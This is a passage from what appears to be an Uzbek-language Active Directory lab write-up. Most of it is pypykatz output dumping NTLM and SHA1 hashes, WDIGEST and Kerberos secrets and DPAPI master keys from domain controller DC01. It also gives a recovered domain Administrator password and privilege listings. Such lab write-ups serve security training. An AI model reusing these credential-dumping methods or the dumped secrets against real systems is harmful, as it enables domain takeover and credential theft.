    password (hex)4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
   == Kerberos ==
    Username: dc01$
    Domain: ATLAS.IO
   == WDIGEST [3e4]==
    username DC01$
    domainname ATLAS
    password 4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
    password (hex)4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb

== LogonSession ==
authentication_id 26442 (674a)
session_id 0
username 
domainname 
logon_server 
logon_time 2025-12-11T20:15:36.777838+00:00
sid None
luid 26442
   == MSV ==
    Username: DC01$
    Domain: ATLAS
    LM: NA
    NT: baf9937b654d3d31a3d77a1c9a4654ef
    SHA1: febd51146525c6d82e77b3af6abd03c43ab74956
    DPAPI: 0000000000000000000000000000000000000000

== LogonSession ==
authentication_id 30389005 (1cfb30d)
session_id 0
username DC01$
domainname ATLAS
logon_server 
logon_time 2025-12-12T22:17:21.088072+00:00
sid S-1-5-18
luid 30389005
   == Kerberos ==
    Username: DC01$
    Domain: ATLAS.IO

== LogonSession ==
authentication_id 30365449 (1cf5709)
session_id 0
username DC01$
domainname ATLAS
logon_server 
logon_time 2025-12-12T22:17:07.459400+00:00
sid S-1-5-18
luid 30365449
   == Kerberos ==
    Username: DC01$
    Domain: ATLAS.IO

== LogonSession ==
authentication_id 23238112 (16295e0)
session_id 0
username DC01$
domainname ATLAS
logon_server 
logon_time 2025-12-12T15:49:58.018252+00:00
sid S-1-5-18
luid 23238112
   == Kerberos ==
    Username: DC01$
    Domain: ATLAS.IO

== LogonSession ==
authentication_id 303808 (4a2c0)
session_id 2
username UMFD-2
domainname Font Driver Host
logon_server 
logon_time 2025-12-11T20:17:47.031827+00:00
sid S-1-5-96-0-2
luid 303808
   == MSV ==
    Username: DC01$
    Domain: ATLAS
    LM: NA
    NT: baf9937b654d3d31a3d77a1c9a4654ef
    SHA1: febd51146525c6d82e77b3af6abd03c43ab74956
    DPAPI: 0000000000000000000000000000000000000000
   == WDIGEST [4a2c0]==
    username DC01$
    domainname ATLAS
    password 4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
    password (hex)4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
   == Kerberos ==
    Username: DC01$
    Domain: ATLAS.io
    Password: 4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
    password (hex)4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
   == WDIGEST [4a2c0]==
    username DC01$
    domainname ATLAS
    password 4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
    password (hex)4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb

== LogonSession ==
authentication_id 997 (3e5)
session_id 0
username LOCAL SERVICE
domainname NT AUTHORITY
logon_server 
logon_time 2025-12-11T20:15:46.012031+00:00
sid S-1-5-19
luid 997
   == Kerberos ==
    Username: 
    Domain: 

== LogonSession ==
authentication_id 48263 (bc87)
session_id 1
username DWM-1
domainname Window Manager
logon_server 
logon_time 2025-12-11T20:15:45.449165+00:00
sid S-1-5-90-0-1
luid 48263
   == MSV ==
    Username: DC01$
    Domain: ATLAS
    LM: NA
    NT: baf9937b654d3d31a3d77a1c9a4654ef
    SHA1: febd51146525c6d82e77b3af6abd03c43ab74956
    DPAPI: 0000000000000000000000000000000000000000
   == WDIGEST [bc87]==
    username DC01$
    domainname ATLAS
    password 4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
    password (hex)4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
   == Kerberos ==
    Username: DC01$
    Domain: ATLAS.io
    Password: 4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
    password (hex)4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
   == WDIGEST [bc87]==
    username DC01$
    domainname ATLAS
    password 4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
    password (hex)4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb

== LogonSession ==
authentication_id 30194 (75f2)
session_id 0
username UMFD-0
domainname Font Driver Host
logon_server 
logon_time 2025-12-11T20:15:43.246114+00:00
sid S-1-5-96-0-0
luid 30194
   == MSV ==
    Username: DC01$
    Domain: ATLAS
    LM: NA
    NT: baf9937b654d3d31a3d77a1c9a4654ef
    SHA1: febd51146525c6d82e77b3af6abd03c43ab74956
    DPAPI: 0000000000000000000000000000000000000000
   == WDIGEST [75f2]==
    username DC01$
    domainname ATLAS
    password 4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
    password (hex)4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
   == Kerberos ==
    Username: DC01$
    Domain: ATLAS.io
    Password: 4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
    password (hex)4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
   == WDIGEST [75f2]==
    username DC01$
    domainname ATLAS
    password 4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
    password (hex)4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb

== LogonSession ==
authentication_id 23238534 (1629786)
session_id 0
username DC01$
domainname ATLAS
logon_server 
logon_time 2025-12-12T15:49:58.674361+00:00
sid S-1-5-18
luid 23238534
   == Kerberos ==
    Username: DC01$
    Domain: ATLAS.IO

== LogonSession ==
authentication_id 212721 (33ef1)
session_id 0
username DC01$
domainname ATLAS
logon_server 
logon_time 2025-12-11T20:16:26.250531+00:00
sid S-1-5-18
luid 212721
   == Kerberos ==
    Username: DC01$
    Domain: ATLAS.IO

== LogonSession ==
authentication_id 999 (3e7)
session_id 0
username DC01$
domainname ATLAS
logon_server 
logon_time 2025-12-11T20:15:36.027660+00:00
sid S-1-5-18
luid 999
   == WDIGEST [3e7]==
    username DC01$
    domainname ATLAS
    password 4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
    password (hex)4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
   == Kerberos ==
    Username: dc01$
    Domain: ATLAS.IO
   == WDIGEST [3e7]==
    username DC01$
    domainname ATLAS
    password 4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
    password (hex)4b4cd33249d21a7a28e0b15849b8b0dcd40faa844e0cf0f5c51ce6e651e3b83a9640bb4a0a7b1187f1123a0afd5511d7da599aed9b842a750b64ae69827b0bb7dfef5aa157cb07dee38c8aae82d5d098b63e127e5fdd29fbfb8c7d7a6ccacc337fa719c1f40d5c54025b874220b5f9c5a4a4f6c11a3070cf157b5733c837db14498f2cac888c2578347df0acb280cf05f7fc8db688819a533de68993c8fdfc7f3244272e46bb1e25c9ea4ff62bdd259691cca395b57cc8a22993ecbbce582757493b849c20353d7e68c68540685c3ab9a4dbfe16c21dc770f3a9d142b4375fd82e0e0e3786070ddbfbd47d55d2909adb
   == DPAPI [3e7]==
    luid 999
    key_guid afc18f3b-b2ce-4817-b9ec-6276cdb9acbd
    masterkey 4637b88f5c742cb9aaf2c0ea012d09ca462c356e81b5ba367b08bbee2e1412d207db0861e982cb7745341070096148b0fb9b5b0fba06306a314b418c7219ea83
    sha1_masterkey 070f157f3400a7a09fe3d1fbfa71d150140ad54b
   == DPAPI [3e7]==
    luid 999
    key_guid aeecfd74-0ad4-476f-b4db-949ed195b17e
    masterkey 52923ffda243f51890902b63f355159cdd665d9c09f26c955f4fa3921ae151f3910902d3d6b4a29e729e72be7460853081751bc3e2073bcd4c9d3fe3f0d3120a
    sha1_masterkey 67ccbbc0eea9197fff91e30833c7f491993338b4
   == DPAPI [3e7]==
    luid 999
    key_guid 6dda8734-554e-4091-a843-f09051bcc7a0
    masterkey a34e8c19c76bf5847f25429758938a038cf6d87f92d8526c5632e696e886d1bb11659db55b51f2b260d84307335eca65863b520a186517104a34164e51665d6d
    sha1_masterkey d3e2b668152479320e08e83efc2b565a28e663c4
   == DPAPI [3e7]==
    luid 999
    key_guid 0160d108-3a04-476a-8b7a-5761c4ae5092
    masterkey cdd79438029ce4fcddf88b3b6f8cbd3b2a8a1a325da42afe185d91b65bd54fc6cb32c2cb14de4293bc24177051aa82fdc3d3a5fc8bfafa8fc8f797d9e6c73b8d
    sha1_masterkey be360ba70c6c8f43946e772be00c979d87814e6c
```

`pypykatz` natijasiga ko‘ra :

```
== WDIGEST [5c856]==
username Administrator
domainname ATLAS
password adminDC01
password (hex) 610064006d0069006e004400430030003100000000000000
```

Demak, Domen Administrator paroli: adminDC01

![image.png](Active%20Directory%20(Jalolov%20Javohir)/image%2014.png)

![image.png](Active%20Directory%20(Jalolov%20Javohir)/image%2015.png)

![image.png](Active%20Directory%20(Jalolov%20Javohir)/image%2016.png)

```bash
whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                            Description                                                        State
========================================= ================================================================== =======
SeIncreaseQuotaPrivilege                  Adjust memory quotas for a process                                 Enabled
SeMachineAccountPrivilege                 Add workstations to domain                                         Enabled
SeSecurityPrivilege                       Manage auditing and security log                                   Enabled
SeTakeOwnershipPrivilege                  Take ownership of files or other objects                           Enabled
SeLoadDriverPrivilege                     Load and unload device drivers                                     Enabled
SeSystemProfilePrivilege                  Profile system performance                                         Enabled
SeSystemtimePrivilege                     Change the system time                                             Enabled
SeProfileSingleProcessPrivilege           Profile single process                                             Enabled
SeIncreaseBasePriorityPrivilege           Increase scheduling priority                                       Enabled
SeCreatePagefilePrivilege                 Create a pagefile                                                  Enabled
SeBackupPrivilege                         Back up files and directories                                      Enabled
SeRestorePrivilege                        Restore files and directories                                      Enabled
SeShutdownPrivilege                       Shut down the system                                               Enabled
SeDebugPrivilege                          Debug programs                                                     Enabled
SeSystemEnvironmentPrivilege              Modify firmware environment values                                 Enabled
SeChangeNotifyPrivilege                   Bypass traverse checking                                           Enabled
SeRemoteShutdownPrivilege                 Force shutdown from a remote system                                Enabled
SeUndockPrivilege                         Remove computer from docking station                               Enabled
SeEnableDelegationPrivilege               Enable computer and user accounts to be trusted for delegation     Enabled
SeManageVolumePrivilege                   Perform volume maintenance tasks                                   Enabled
SeImpersonatePrivilege                    Impersonate a client after authentication                          Enabled
SeCreateGlobalPrivilege                   Create global objects                                              Enabled
SeIncreaseWorkingSetPrivilege             Increase a process working set                                     Enabled
SeTimeZonePrivilege                       Change the time zone                                               Enabled
SeCreateSymbolicLinkPrivilege             Create symbolic links                                              Enabled
SeDelegateSessionUserImpersonatePrivilege Obtain an impersonation token for another user in the same session Enabled

```

![image.png](Active%20Directory%20(Jalolov%20Javohir)/image%2017.png)